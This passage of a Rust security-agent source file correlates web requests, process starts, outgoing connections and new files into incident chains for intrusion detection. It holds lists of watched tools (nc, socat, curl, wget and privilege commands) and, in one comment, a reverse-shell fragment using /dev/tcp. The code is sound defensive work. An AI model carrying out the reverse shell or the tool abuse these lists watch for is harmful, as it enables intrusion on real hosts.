//! Chain correlation (stage E3, trial only): web request -> process -> connection -> new file, joined in short time
//! windows, so that one incident can be told as one story instead of five separate alarms.
//!
//! * Pure and bounded: ring buffers with fixed caps and ages, no file access, no regular expressions on the hot path.
//! * Honest: every node carries where it came from (`source`), how exact its time is (`t_prec`), and an `outcome` that is
//!   `succeeded` or `blocked` only when a named source proves it (`outcome_by`), otherwise `unknown`. Every edge carries a
//!   confidence and its basis. What the sensors could not see is written down as a `gap` with a reason, not papered over.
//! * Structured: the result is the document `tyrosec.chain/1` (see `chainwire.rs`), not English sentences. The old `links`
//!   (text for the local trial log) are still produced.
//! * Off unless the eBPF sensors run (`set_enabled`) or the minimal mode is switched on (`set_minimal`: only web log and
//!   new files, no kernel sensor). Sending to the central server is a second opt-in (`set_send`), bounded by a flood
//!   brake (`Sender`). It never decides to block anything.
//!
//! Lives in `tyrosd-core` (not in `detect`) because both the access-log reader and the sensor supervisor feed it and
//! neither depends on `detect`.

use crate::chainwire::{self, scrub, scrub_file, scrub_path};
use serde::Serialize;
use serde_json::{json, Map, Value};
use std::collections::{BTreeMap, HashMap, HashSet, VecDeque};
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::Mutex;

/// Window between a web request and the program it started (seconds)
pub const WINDOW_MS: i64 = 5_000;
/// An access log is read a moment after the request happened (buffering, polling): a request may arrive up to this much
/// AFTER the program it started
pub const LATE_MS: i64 = 3_000;
/// How long after the start a connection of that process tree still belongs to the chain
pub const NET_WINDOW_MS: i64 = 60_000;
const MAX_WEB: usize = 10_000;
const MAX_PROCS: usize = 5_000;
const MAX_FILES: usize = 1_000;
const KEEP_MS: i64 = 120_000;
/// Status codes that are scanner noise, not a request that did something
const NOISE: [u16; 6] = [400, 403, 404, 405, 429, 444];
/// request nodes one chain takes for later requests to a file it knows (bounded: a web shell is used again and again)
const MAX_REQ_NODES: usize = 6;
/// the access log line of a request is read a moment BEFORE the event of the kernel sensor for the program it started can be
/// (batched events): the log may lead by this much
const TOL_MS: i64 = 500;

/// Parents that run web code
const WEB_PARENTS: &[&str] = &["php-fpm", "php-cgi", "lsphp", "nginx", "apache2", "httpd", "node", "gunicorn", "uwsgi", "java", "tomcat"];
/// Web servers and PHP application servers: the ancestors under which a PHP program counts as web code (no `node`/`java`: those run
/// all kinds of tools). `frankenphp` and `fcgiwrap` run PHP for web requests as well.
const WEB_SERVERS: &[&str] = &["php-fpm", "php-cgi", "lsphp", "nginx", "apache2", "httpd", "litespeed", "lshttpd", "frankenphp", "fcgiwrap"];
/// 0.9.21: parents that start PHP workers for web requests but are no `starts_with` name: RoadRunner (`rr`, `roadrunner`). Exact names, so that
/// `rrdtool` or `rrsync` do not count.
fn app_server_comm(pcomm: &str) -> bool {
    pcomm == "rr" || pcomm == "roadrunner" || pcomm.starts_with("roadrunner-")
}

fn web_server_comm(pcomm: &str) -> bool {
    WEB_SERVERS.iter().any(|w| pcomm.starts_with(w)) || app_server_comm(pcomm)
}

/// how many generations above a PHP program are looked at for a web server. A chain this long is no cron job: running out of
/// generations counts as web code (a web shell must not get out of sight by nesting `php` in `php`).
const PHP_ANCESTORS: usize = 16;

/// A process name that runs web code (by its name alone)
pub fn is_web_comm(comm: &str) -> bool {
    WEB_PARENTS.iter().any(|w| comm.starts_with(w))
}

/// The command line interpreter of PHP (`php`, `php8.3`, `php-cli`): runs `artisan`, composer, wp-cli, cron jobs. The name says
/// nothing about web code: PHP-FPM workers are `php-fpm*`, FastCGI `php-cgi`/`lsphp`, mod_php runs inside `apache2`.
pub fn is_php_cli_comm(comm: &str) -> bool {
    comm.starts_with("php") && !is_web_comm(comm)
}

/// Does the command line make a PHP interpreter a server of its own (`php -S host:port`, `php artisan serve`, `console server:run`)?
/// Only the arguments up to and just behind the script count: `php job.php -S` is a job. 0.9.21: also Laravel Octane (`artisan
/// octane:start|octane:frankenphp|octane:swoole|octane:roadrunner`), Laravel-S (`artisan laravels start`), Hyperf (`bin/hyperf.php start`) and
/// Workerman (`start.php start`); RoadRunner's workers are found by their parent `rr`. A ReactPHP server is a script like any other and
/// stays unrecognised (a name alone says nothing); so does `caddy php-server` (PHP runs inside the caddy process, no PHP child to judge).
pub fn php_serves(argv: &[String]) -> bool {
    let mut it = argv.iter().skip(1);
    while let Some(a) = it.next() {
        if a == "-S" || (a.starts_with("-S") && a.len() > 2) {
            return true;
        }
        if matches!(a.as_str(), "-d" | "-c" | "-r" | "-f" | "-z") {
            it.next();
            continue;
        }
        if a.starts_with('-') {
            continue;
        }
        // the script: `serve` / `server:run` / `server:start` right behind it
        let script = a.rsplit('/').next().unwrap_or(a).to_ascii_lowercase();
        let in_workerman = a.to_ascii_lowercase().split('/').any(|p| p.contains("workerman") || p.contains("webman"));
        let next = it.next().map(String::as_str);
        let daemon_flag = it.next().is_some_and(|x| x == "-d" || x == "-g");
        return match next {
            Some("serve" | "server:run" | "server:start") => true,
            // Laravel Octane (Swoole, RoadRunner, FrankenPHP), Laravel-S, Swoole HTTP
            Some("octane:start" | "octane:frankenphp" | "octane:swoole" | "octane:roadrunner" | "laravels" | "swoole:http") => script == "artisan",
            // Hyperf and Workerman: the daemon is started with `start` right behind the script
            // `start.php` is a very common script name: only with workerman/webman in its path or with the daemon flag `-d`
            Some("start" | "restart") => script == "hyperf.php" || (script == "start.php" && (in_workerman || daemon_flag)),
            _ => false,
        };
    }
    false
}

/// Is a PHP program (pid `php_pid`, found through `parent_of`: pid -> (comm of its parent, pid of its parent)) below a web server
/// (CGI under Apache, `php` started by a web worker) or a server of its own? The sensor records that for every PHP start and
/// hands it down to the PHP programs it starts (`php_flag`), so nesting does not matter. A PHP program that nobody knows is treated
/// as before (web code): nothing is lost, only the program that is known to run under cron, a shell or a service stops counting.
/// Unknown further up: a PHP program there is web code too (fail open); a shell or a scheduler there ends the search (a shell below
/// a web server has set off the rules on its own).
fn php_under_web(php_pid: u32, parent_of: &dyn Fn(u32) -> Option<(String, u32)>) -> bool {
    walk_up(php_pid, true, parent_of)
}

fn walk_up(start: u32, start_is_php: bool, parent_of: &dyn Fn(u32) -> Option<(String, u32)>) -> bool {
    let mut cur = start;
    let mut cur_is_php = start_is_php;
    for _ in 0..PHP_ANCESTORS {
        if let Some(w) = php_flag(cur) {
            return w;
        }
        let Some((pcomm, ppid)) = parent_of(cur) else { return cur_is_php };
        if web_server_comm(&pcomm) {
            return true;
        }
        if ppid <= 1 || ppid == cur {
            return false;
        }
        cur = ppid;
        cur_is_php = is_php_cli_comm(&pcomm);
    }
    true
}

/// PHP interpreters the kernel sensor saw start: pid -> (comm of the parent, pid of the parent, web code?). Independent of the chain
/// switch and of the process table (which needs the proc connector); small: only PHP program names, at most `MAX_PHP` entries.
const MAX_PHP: usize = 1024;
struct PhpEntry {
    pcomm: String,
    ppid: u32,
    /// below a web server or a server of its own (decided at its start, handed down to the PHP programs it starts)
    web: bool,
}
#[derive(Default)]
struct PhpSeen {
    map: HashMap<u32, PhpEntry>,
    order: VecDeque<u32>,
}
static PHP_SEEN: Mutex<Option<PhpSeen>> = Mutex::new(None);

fn php_flag(pid: u32) -> Option<bool> {
    PHP_SEEN.lock().ok().and_then(|g| g.as_ref().and_then(|s| s.map.get(&pid).map(|e| e.web)))
}

/// A program start of the kernel sensor (called for every exec): remember the parent of a PHP interpreter and whether it is web code
/// (its parent is a web server, its parent is web code, or its own arguments make it a server). Any other program under that pid
/// removes a stale entry (the pid was reused; the sensor sends no exit events).
pub fn note_php(comm: &str, pid: u32, ppid: u32, pcomm: &str, argv: &[String]) {
    if !is_php_cli_comm(comm) {
        if let Ok(mut g) = PHP_SEEN.lock() {
            if let Some(s) = g.as_mut() {
                if s.map.remove(&pid).is_some() {
                    s.order.retain(|p| *p != pid);
                }
            }
        }
        return;
    }
    // decided before the lock is taken: the walk takes it itself
    let pcomm: String = pcomm.chars().take(32).collect();
    let web = php_serves(argv) || web_server_comm(&pcomm) || (ppid > 1 && walk_up(ppid, is_php_cli_comm(&pcomm), &parent_of_table));
    if let Ok(mut g) = PHP_SEEN.lock() {
        let s = g.get_or_insert_with(PhpSeen::default);
        if s.map.insert(pid, PhpEntry { pcomm, ppid, web }).is_some() {
            s.order.retain(|p| *p != pid);
        }
        s.order.push_back(pid);
        while s.order.len() > MAX_PHP {
            if let Some(o) = s.order.pop_front() {
                s.map.remove(&o);
            }
        }
    }
}

/// parent of a process from what the sensor saw (PHP interpreters), else from the process table of the agent (proc connector)
fn parent_of_table(pid: u32) -> Option<(String, u32)> {
    if let Some(r) = PHP_SEEN.lock().ok().and_then(|g| g.as_ref().and_then(|s| s.map.get(&pid).map(|e| (e.pcomm.clone(), e.ppid)))) {
        return Some(r);
    }
    let e = crate::proctable::get(pid as i32, None)?;
    let ppid = u32::try_from(e.ppid).ok()?;
    let p = crate::proctable::get(e.ppid, None)?;
    Some((p.comm, ppid))
}

/// Does a program whose parent is `pcomm` (pid `ppid`) have a web process as its parent? A web server or worker by name; a PHP
/// interpreter only below a web server (cron, systemd timers and shells that run `php artisan ...` are not web code).
pub fn web_parent(pcomm: &str, ppid: u32) -> bool {
    if is_web_comm(pcomm) {
        return true;
    }
    if !is_php_cli_comm(pcomm) {
        return false;
    }
    let known = if enabled() { with(|c| php_under_web(ppid, &|p| c.parent_of(p))) } else { None };
    known.unwrap_or_else(|| php_under_web(ppid, &parent_of_table))
}
const TOOLS: &[&str] = &["sh", "bash", "dash", "zsh", "nc", "ncat", "netcat", "socat", "curl", "wget", "python", "python3", "perl", "ruby", "busybox"];
/// Programs of an SSH session that are recorded besides `TOOLS` (everything else - `ls`, `cd`, editors - is not a step of the story and
/// never leaves the host); the children of a recorded program are recorded whatever they are
const SESSION_TOOLS: &[&str] = &["sudo", "su", "crontab", "at", "ssh", "scp", "useradd", "adduser", "usermod", "passwd", "chpasswd", "base64", "nohup", "insmod", "modprobe", "nmap", "openssl"];
/// a session chain stays open this long after the login (the commands come when the person types them)
const SESSION_MS: i64 = 8 * 3_600_000;
/// children of a session program add weight only up to this score (a long session does not grow without bound)
const SESSION_SCORE_CAP: u32 = 40;
const MAX_SESSIONS: usize = 32;
/// how many parents are followed up from a program to the sshd session
const SESSION_STEPS: usize = 8;
const SESSION_MEMO_MS: i64 = 30_000;
/// Folders whose new PHP files are generated code (caches, dependencies): no chain starts from them
const NOISY_DIRS: &[&str] = &["/cache/", "/node_modules/", "/vendor/", "/storage/framework/", "/var/cache/", "/.git/", "/tmp/"];

static ENABLED: AtomicBool = AtomicBool::new(false);
static MINIMAL: AtomicBool = AtomicBool::new(false);
static CORR: Mutex<Option<Correlator>> = Mutex::new(None);
/// chains that appeared or grew, for whoever reports them (the sensor supervisor); bounded
static OUTBOX: Mutex<VecDeque<Chain>> = Mutex::new(VecDeque::new());
static SENDER: Mutex<Option<Sender>> = Mutex::new(None);
static SEND_ON: AtomicBool = AtomicBool::new(false);
/// `TYROSD_CHAIN=0` (or `set_kill`): nothing is correlated or kept in memory, not even with the eBPF sensors running (M4)
static KILL: AtomicBool = AtomicBool::new(false);
/// some SSH session is open (a cheap test for the sensor: the exit of a program matters only then)
/// the agent runs in a PID namespace other than the initial one (`/proc/self/ns/pid` is not `pid:[4026531836]`, `PROC_PID_INIT_INO`); false when
/// it cannot be read (then everything stays as on a normal host). Read once.
pub fn foreign_pid_namespace() -> bool {
    #[cfg(test)]
    {
        let o = TEST_FOREIGN_NS.load(Ordering::Relaxed);
        if o != 0 {
            return o == 2;
        }
    }
    static NS: std::sync::OnceLock<bool> = std::sync::OnceLock::new();
    *NS.get_or_init(|| std::fs::read_link("/proc/self/ns/pid").is_ok_and(|l| foreign_ns_link(&l.to_string_lossy())))
}

fn foreign_ns_link(link: &str) -> bool {
    link.starts_with("pid:[") && link != "pid:[4026531836]"
}

#[cfg(test)]
static TEST_FOREIGN_NS: std::sync::atomic::AtomicU8 = std::sync::atomic::AtomicU8::new(0);

static SESS_OPEN: AtomicBool = AtomicBool::new(false);
/// tests that switch the global state (switches, ring, sender) take turns
#[cfg(test)]
static TEST_GLOBAL: Mutex<()> = Mutex::new(());

/// Hard off switch: also stops the in-memory correlation of the full mode. The agent sets it from `TYROSD_CHAIN=0`.
pub fn set_kill(on: bool) {
    KILL.store(on, Ordering::Relaxed);
    if on {
        ENABLED.store(false, Ordering::Relaxed);
        MINIMAL.store(false, Ordering::Relaxed);
        SEND_ON.store(false, Ordering::Relaxed);
        if let Ok(mut g) = CORR.lock() {
            *g = None;
        }
        if let Ok(mut g) = SENDER.lock() {
            *g = None;
        }
        if let Ok(mut g) = OUTBOX.lock() {
            g.clear();
        }
        // the ring of recent program starts holds command lines that are not redacted yet (N3)
        recent_clear();
        SESS_OPEN.store(false, Ordering::Relaxed);
    }
}

fn killed() -> bool {
    KILL.load(Ordering::Relaxed) || std::env::var("TYROSD_CHAIN").is_ok_and(|v| v == "0")
}

/// Takes the chains that appeared or grew since the last call
pub fn drain() -> Vec<Chain> {
    OUTBOX.lock().map(|mut g| g.drain(..).collect()).unwrap_or_default()
}

pub fn now_ms() -> i64 {
    std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).map(|d| d.as_millis() as i64).unwrap_or(0)
}

fn out(v: Vec<Chain>) -> Vec<Chain> {
    if !v.is_empty() {
        if let Ok(mut g) = OUTBOX.lock() {
            for c in &v {
                if g.len() >= 200 {
                    g.pop_front();
                }
                g.push_back(c.clone());
            }
        }
        if SEND_ON.load(Ordering::Relaxed) {
            if let Ok(mut g) = SENDER.lock() {
                let now = now_ms();
                let s = g.get_or_insert_with(Sender::default);
                for c in &v {
                    s.offer(c, now);
                }
            }
        }
    }
    v
}

/// Full mode: the kernel sensors run (called by the sensor supervisor)
pub fn set_enabled(on: bool) {
    let on = on && !killed();
    ENABLED.store(on, Ordering::Relaxed);
    if !on {
        recent_clear();
        SESS_OPEN.store(false, Ordering::Relaxed);
    }
    if !on && !MINIMAL.load(Ordering::Relaxed) {
        if let Ok(mut g) = CORR.lock() {
            *g = None;
        }
    }
}

/// Minimal mode (opt-in, no kernel sensor needed): chains from the access log and new web files only
pub fn set_minimal(on: bool) {
    let on = on && !killed();
    MINIMAL.store(on, Ordering::Relaxed);
    if !on && !ENABLED.load(Ordering::Relaxed) {
        if let Ok(mut g) = CORR.lock() {
            *g = None;
        }
    }
}

pub fn minimal() -> bool {
    MINIMAL.load(Ordering::Relaxed)
}

/// Chains are noted (full or minimal mode)
pub fn enabled() -> bool {
    ENABLED.load(Ordering::Relaxed) || MINIMAL.load(Ordering::Relaxed)
}

/// Switches from the text of `chain.conf` (words `minimal` and `send`; anything else is ignored; empty = everything off)
pub fn apply_conf(text: &str) {
    let w: Vec<&str> = text.split_whitespace().collect();
    set_minimal(w.contains(&"minimal"));
    set_send(w.contains(&"send"));
}

/// Sending to the central server (second opt-in, default off)
pub fn set_send(on: bool) {
    let on = on && !killed();
    SEND_ON.store(on, Ordering::Relaxed);
    if !on {
        if let Ok(mut g) = SENDER.lock() {
            *g = None;
        }
    }
}

pub fn send_enabled() -> bool {
    SEND_ON.load(Ordering::Relaxed)
}

/// `on` (kernel sensors run), `off` (minimal mode, no kernel sensor); `degraded` is decided per chain (lost events)
pub fn sensor_state() -> &'static str {
    if ENABLED.load(Ordering::Relaxed) {
        "on"
    } else if MINIMAL.load(Ordering::Relaxed) {
        "off"
    } else {
        "none"
    }
}

fn with<R>(f: impl FnOnce(&mut Correlator) -> R) -> Option<R> {
    let (r, retired) = {
        let mut g = CORR.lock().ok()?;
        let c = g.get_or_insert_with(Correlator::default);
        c.minimal = !ENABLED.load(Ordering::Relaxed);
        let r = f(c);
        (r, std::mem::take(&mut c.retired))
    };
    // a chain that became part of another one must not be sent on its own
    if !retired.is_empty() {
        if let Ok(mut g) = SENDER.lock() {
            if let Some(s) = g.as_mut() {
                for id in retired {
                    s.forget(&id);
                }
            }
        }
    }
    Some(r)
}

/// The time a request counts at, and whether it comes from the log line: the middle of the log second (the line has a one-second
/// raster), never later than the read time; a log time in the future or older than anything that could still be joined is not
/// believed.
pub fn web_time(read_ms: i64, log_ms: i64) -> (i64, bool) {
    if log_ms > 0 && log_ms <= read_ms + 2_000 && log_ms >= read_ms - KEEP_MS {
        ((log_ms + 500).min(read_ms.max(log_ms)), true)
    } else {
        (read_ms, false)
    }
}

/// An access-log request (called by the log reader while chains are on). `read_ms` = when the line was read, `log_ms` = the
/// time in the line (0 = not known). The log time is the truth (a busy server is read seconds late); it has a one-second
/// raster, so the middle of that second is used. A time in the future or from before anything could still be joined is not
/// believed: the read time stands in, marked `inferred` with a `log_delay` gap (M6).
pub fn note_web(read_ms: i64, log_ms: i64, ip: &str, method: &str, path: &str, status: u16, size: u64) -> Vec<Chain> {
    if !enabled() {
        return vec![];
    }
    let (ts_ms, log_time) = web_time(read_ms, log_ms);
    out(with(|c| c.web(Web { ts_ms, ip: ip.chars().take(64).collect(), method: method.chars().take(8).collect(), path: path.chars().take(200).collect(), status, size, log_time })).unwrap_or_default())
}

/// Cheap pre-check for the sensor: does the chain logic need this program start at all? Only starts below a web process
/// and below programs already in a chain are recorded.
pub fn interested(ppid: u32, pcomm: &str) -> bool {
    interested_uid(ppid, pcomm, None)
}

/// like `interested`, with the user id of the program (an SSH session's first program is found by its user, see `Correlator::session_by_user`)
pub fn interested_uid(ppid: u32, pcomm: &str, uid: Option<u32>) -> bool {
    if !ENABLED.load(Ordering::Relaxed) {
        return false;
    }
    if is_web_comm(pcomm) {
        return true;
    }
    with(|c| c.procs.get(&ppid).is_some_and(|n| n.root.is_some()) || (is_php_cli_comm(pcomm) && php_under_web(ppid, &|p| c.parent_of(p))) || c.session_of(ppid).is_some() || c.session_by_user(pcomm, uid, now_ms(), ppid, "").is_some()).unwrap_or(false)
}

/// A confirmed SSH login (0.9.21, chain/1 login root): the sshd session process `session_pid` becomes the root of a chain "login ->
/// the programs of the session". Only logins after many failed attempts (the caller decides) are passed in. Returns chains that
/// became visible (the login alone is never an incident: it is sent only when programs of the session joined it).
pub fn note_login(ts_ms: i64, session_pid: u32, user: &str, ip: &str, method: &str) -> Vec<Chain> {
    if !ENABLED.load(Ordering::Relaxed) {
        return vec![];
    }
    // the log line of the login reaches the agent a few hundred milliseconds late (journal), a scripted session starts its programs at once:
    // what the sensor saw in the last seconds is joined afterwards
    let back: Vec<Recent> = RECENT.lock().map(|g| g.iter().filter(|r| r.ts() >= ts_ms - REPLAY_BACK_MS).cloned().collect()).unwrap_or_default();
    out(with(|c| {
        let mut v = c.login(ts_ms, session_pid, user, ip, method);
        if !v.is_empty() {
            v.extend(c.replay(back));
        }
        v
    })
    .unwrap_or_default())
}

/// Program starts and connections of the last seconds, as the sensor saw them (not yet judged, command line NOT yet redacted): a login
/// that is noticed late can still claim the programs it started (`note_login`). Bounded by time and number; cleared when the correlation ends.
#[derive(Clone)]
enum Recent {
    Exec { ts: i64, pid: u32, ppid: u32, uid: u32, comm: String, pcomm: String, file: String, args: String, cgroup: u64 },
    Conn(Conn),
}

impl Recent {
    fn ts(&self) -> i64 {
        match self {
            Recent::Exec { ts, .. } => *ts,
            Recent::Conn(c) => c.ts_ms,
        }
    }
}

static RECENT: Mutex<VecDeque<Recent>> = Mutex::new(VecDeque::new());
const RECENT_MS: i64 = 15_000;
const RECENT_MAX: usize = 4_096;
/// characters of the joined arguments kept raw in the ring (masking comes later and the result is cut at 300)
const RECENT_ARGS: usize = 600;
/// how far before the log line of a login its programs are looked for
const REPLAY_BACK_MS: i64 = 5_000;

fn recent_clear() {
    if let Ok(mut g) = RECENT.lock() {
        g.clear();
        g.shrink_to_fit();
    }
}

/// Entries older than `RECENT_MS` are dropped (the sender thread calls this every second: after the last program start nothing stays in memory)
fn recent_prune(now: i64) {
    if let Ok(mut g) = RECENT.lock() {
        if g.is_empty() {
            return;
        }
        let cut = now - RECENT_MS;
        while g.front().is_some_and(|f| f.ts() < cut) {
            g.pop_front();
        }
        if g.is_empty() {
            g.shrink_to_fit();
        }
    }
}

/// start time of the newest program start with this pid in the ring
fn recent_exec_ts(pid: u32) -> Option<i64> {
    RECENT.lock().ok()?.iter().rev().find_map(|r| match r {
        Recent::Exec { pid: p, ts, .. } if *p == pid => Some(*ts),
        _ => None,
    })
}

fn recent_push(r: Recent) {
    if let Ok(mut g) = RECENT.lock() {
        let cut = r.ts() - RECENT_MS;
        while g.front().is_some_and(|f| f.ts() < cut) || g.len() >= RECENT_MAX {
            g.pop_front();
        }
        g.push_back(r);
    }
}

/// The command line of a program as the chain keeps it: the arguments (eight at most) joined, secrets masked FIRST, then shortened to 300 characters.
/// Both ways in (the sensor for a program of a known session, the replay of the ring after a late login) use this one function (M4).
pub fn session_args(argv: &[String]) -> String {
    let prog = argv.first().map(|a| base_of(a)).unwrap_or("");
    redact_args(prog, &argv.iter().skip(1).take(8).cloned().collect::<Vec<_>>().join(" "))
}

/// the same for a command line that is joined already. The rules for command lines (`mysql -p...`, `curl -u user:...`, `sshpass -p ...`) look
/// for the NAME of the program in front of the option, but the arguments of a program start do not carry it: it is put in front for the
/// masking and taken off again (otherwise `-pSECRET` of a bare `mysql` start passed unmasked).
fn redact_args(prog: &str, args: &str) -> String {
    if prog.is_empty() {
        return crate::redact::redact_text(args).chars().take(300).collect();
    }
    let head = format!("{prog} ");
    let masked = crate::redact::redact_text(&format!("{head}{args}"));
    masked.strip_prefix(head.as_str()).unwrap_or(&masked).chars().take(300).collect()
}

/// The sensor calls this for EVERY program start (cheap: two small strings), before it asks `interested`. The command line is NOT redacted
/// here (that costs about ten times the rest); it is cut at 600 characters - more than the 300 that survive masking - and masked when a
/// session takes the program over (`replay`).
pub fn note_recent_exec(ts_ms: i64, pid: u32, ppid: u32, uid: u32, comm: &str, pcomm: &str, file: &str, argv: &[String], cgroup: u64) {
    if !ENABLED.load(Ordering::Relaxed) {
        return;
    }
    let args: String = argv.iter().skip(1).take(8).cloned().collect::<Vec<_>>().join(" ").chars().take(RECENT_ARGS).collect();
    recent_push(Recent::Exec { ts: ts_ms, pid, ppid, uid, comm: comm.into(), pcomm: pcomm.into(), file: file.into(), args, cgroup });
}

/// A program ended (sensor `Exit`): a shell or tool of a session is forgotten, the end of the session process closes the session (M2: a pid
/// that is given out again must not carry the old story). Cheap while no session is open.
pub fn note_exit(pid: u32) {
    if !ENABLED.load(Ordering::Relaxed) || !SESS_OPEN.load(Ordering::Relaxed) {
        return;
    }
    with(|c| c.exit(pid));
}

/// The sensor calls this for every outgoing connection (next to `note_conn`)
pub fn note_recent_conn(c: &Conn) {
    if ENABLED.load(Ordering::Relaxed) {
        recent_push(Recent::Conn(c.clone()));
    }
}

/// A program start of the kernel sensor; returns chains that became complete
pub fn note_exec(p: Proc) -> Vec<Chain> {
    if !ENABLED.load(Ordering::Relaxed) {
        return vec![];
    }
    out(with(|c| c.exec(p)).unwrap_or_default())
}

/// A connection of the kernel sensor; returns chains that grew
pub fn note_conn(c0: Conn) -> Vec<Chain> {
    if !ENABLED.load(Ordering::Relaxed) {
        return vec![];
    }
    out(with(|c| c.conn(c0)).unwrap_or_default())
}

/// The kernel sensor lost events (ring full, rate limit): chains in the window are marked as having gaps
pub fn note_gap(ts_ms: i64) {
    if enabled() {
        LAST_GAP_MS.store(ts_ms, Ordering::Relaxed);
        with(|c| c.gap(ts_ms));
    }
}

/// time of the last lost-events notice (epoch ms, 0 = none since the start)
static LAST_GAP_MS: std::sync::atomic::AtomicI64 = std::sync::atomic::AtomicI64::new(0);

/// 0.9.21 (inventory `chain_state`): `on` = kernel sensors feed the chains, `degraded` = they do, but events were lost in the last 10 minutes
/// (chains may have gaps), `off` = no kernel sensor (minimal mode or nothing)
pub fn chain_state() -> &'static str {
    if !ENABLED.load(Ordering::Relaxed) {
        return "off";
    }
    let g = LAST_GAP_MS.load(Ordering::Relaxed);
    if g > 0 && now_ms().saturating_sub(g) < 600_000 {
        "degraded"
    } else {
        "on"
    }
}

/// A new file in a web folder. `pid`/`exe` = the writer as far as fanotify names it (0/empty = not known: inotify, scan).
pub fn note_file(ts_ms: i64, path: &str, pid: u32, exe: &str) -> Vec<Chain> {
    note_file_ex(ts_ms, path, pid, exe, &[])
}

/// Like `note_file`, with the names of the writer and its parents as fanotify/procinfo knows them (`lineage[0]` = the writer, then
/// its parents): where the pid numbers of fanotify and the kernel sensor are not the same numbers (agent in a container or a PID
/// namespace of its own: WSL, some container hosts) the chain finds the writer by name and parentage.
pub fn note_file_ex(ts_ms: i64, path: &str, pid: u32, exe: &str, lineage: &[String]) -> Vec<Chain> {
    if !enabled() {
        return vec![];
    }
    out(with(|c| c.file_ex(ts_ms, path, pid, exe, lineage)).unwrap_or_default())
}

/// A measure of the agent finished (block_ip, quarantine, ...): chains it concerns get an `action` node. `target_ip` /
/// `target_path` as in the action; `affects` = what the measure reaches (`new`|`existing`|`both`).
pub fn note_action(ts_ms: i64, kind: &str, target_ip: &str, target_path: &str, ok: bool, affects: &str) -> Vec<Chain> {
    if !enabled() {
        return vec![];
    }
    out(with(|c| c.action(ts_ms, kind, target_ip, target_path, ok, affects)).unwrap_or_default())
}

#[derive(Clone, Debug)]
pub struct Web {
    pub ts_ms: i64,
    pub ip: String,
    pub method: String,
    pub path: String,
    pub status: u16,
    pub size: u64,
    /// `ts_ms` comes from the time written in the log line (false: the time the line was read)
    pub log_time: bool,
}

#[derive(Clone, Debug, Default)]
pub struct Proc {
    pub ts_ms: i64,
    pub pid: u32,
    pub ppid: u32,
    pub uid: Option<u32>,
    pub comm: String,
    pub pcomm: String,
    pub file: String,
    /// redacted command line (at most 300 characters are kept)
    pub args: String,
    pub cgroup: u64,
    /// first 12 characters of the container id (empty = not in a container or unknown)
    pub container: String,
}

#[derive(Clone, Debug, Default)]
pub struct Conn {
    pub ts_ms: i64,
    pub pid: u32,
    /// parent of the process (0 = unknown): a process that connects between fork and exec (`bash -i >& /dev/tcp/...`) is not yet known
    /// by its own pid - its parent is
    pub ppid: u32,
    pub comm: String,
    pub dst: String,
    pub port: u16,
    pub udp: bool,
}

#[derive(Clone, Debug, Serialize, PartialEq)]
pub struct Link {
    pub t: i64,
    pub kind: &'static str,
    pub text: String,
}

/// One step of the story (document node `tyrosec.chain/1`)
#[derive(Clone, Debug, PartialEq)]
pub struct CNode {
    pub id: String,
    pub kind: &'static str,
    /// absolute time in ms (the document stores it relative to the first node)
    pub ts: i64,
    pub t_prec: &'static str,
    pub source: &'static str,
    pub conf: f32,
    pub phase: &'static str,
    pub mitre: &'static str,
    pub props: Map<String, Value>,
    pub outcome: &'static str,
    pub outcome_by: &'static str,
}

#[derive(Clone, Debug, PartialEq)]
pub struct CEdge {
    pub from: String,
    pub to: String,
    pub kind: &'static str,
    pub conf: f32,
    pub source: &'static str,
}

#[derive(Clone, Debug, PartialEq)]
pub struct CGap {
    pub between: Vec<String>,
    pub reason: &'static str,
}

#[derive(Clone, Debug, Serialize, PartialEq, Default)]
pub struct Chain {
    pub id: String,
    pub links: Vec<Link>,
    pub score: u32,
    /// 1.0 = exactly one request fits; lower = several requests could have caused it
    pub confidence: f32,
    /// events the kernel sensor lost around the chain
    pub gaps: u32,
    pub kinds: Vec<&'static str>,
    #[serde(skip)]
    pub nodes: Vec<CNode>,
    #[serde(skip)]
    pub edges: Vec<CEdge>,
    #[serde(skip)]
    pub gap_list: Vec<CGap>,
    /// nodes that did not fit (`more` node in the document)
    #[serde(skip)]
    pub dropped: u32,
    /// program started without a request line in the log: (time of the start, node of the web worker); the line may still come
    #[serde(skip)]
    late: Option<(i64, String)>,
    #[serde(skip)]
    pidmap: HashMap<u32, String>,
    #[serde(skip)]
    next_node: u32,
    /// distinct outgoing connections already noted (hash set: a port scan from a web shell must not cost a linear search each)
    #[serde(skip)]
    net_seen: HashSet<String>,
}

/// text links one chain keeps for the local trial log (the document has its own bounds); more are dropped, not queued
const MAX_LINKS: usize = 96;
/// distinct connections one chain notes; more only count (`dropped`)
const MAX_NET: usize = 64;

/// true at 1, 2, 4, 8 ...: a chain that is already full is reported again only at these counts (a scan of 50 000 ports
/// must not copy the chain 50 000 times)
fn milestone(n: u32) -> bool {
    n.is_power_of_two()
}

struct Spec {
    kind: &'static str,
    ts: i64,
    t_prec: &'static str,
    source: &'static str,
    conf: f32,
    phase: &'static str,
    mitre: &'static str,
    props: Value,
    outcome: &'static str,
    outcome_by: &'static str,
}

impl Spec {
    fn new(kind: &'static str, ts: i64, t_prec: &'static str, source: &'static str, props: Value) -> Spec {
        Spec { kind, ts, t_prec, source, conf: 1.0, phase: "", mitre: "", props, outcome: "unknown", outcome_by: "" }
    }
    fn at(mut self, phase: &'static str, mitre: &'static str) -> Spec {
        self.phase = phase;
        self.mitre = mitre;
        self
    }
    fn conf(mut self, c: f32) -> Spec {
        self.conf = c;
        self
    }
    fn outcome(mut self, o: &'static str, by: &'static str) -> Spec {
        self.outcome = o;
        self.outcome_by = by;
        self
    }
}

fn base_of(file: &str) -> &str {
    file.rsplit('/').next().unwrap_or("")
}

fn ip_text(ip: &str) -> Option<String> {
    ip.parse::<std::net::IpAddr>().ok().map(|a| a.to_string())
}

/// does the request path name this file? (`/up/x.php` -> `/var/www/html/up/x.php`)
fn path_matches(req_path: &str, file: &str) -> bool {
    let r = req_path.split(['?', '#']).next().unwrap_or("");
    r.len() >= 3 && r.starts_with('/') && file.ends_with(r)
}

fn noisy_path(p: &str) -> bool {
    NOISY_DIRS.iter().any(|d| p.contains(d))
}

fn web_outcome(status: u16) -> (&'static str, &'static str) {
    match status {
        200..=399 => ("succeeded", "http_status"),
        400..=499 => ("blocked", "http_status"),
        _ => ("unknown", ""),
    }
}

fn proc_phase(base: &str) -> (&'static str, &'static str) {
    match base {
        "sh" | "bash" | "dash" | "zsh" | "busybox" => ("TA0002", "T1059.004"),
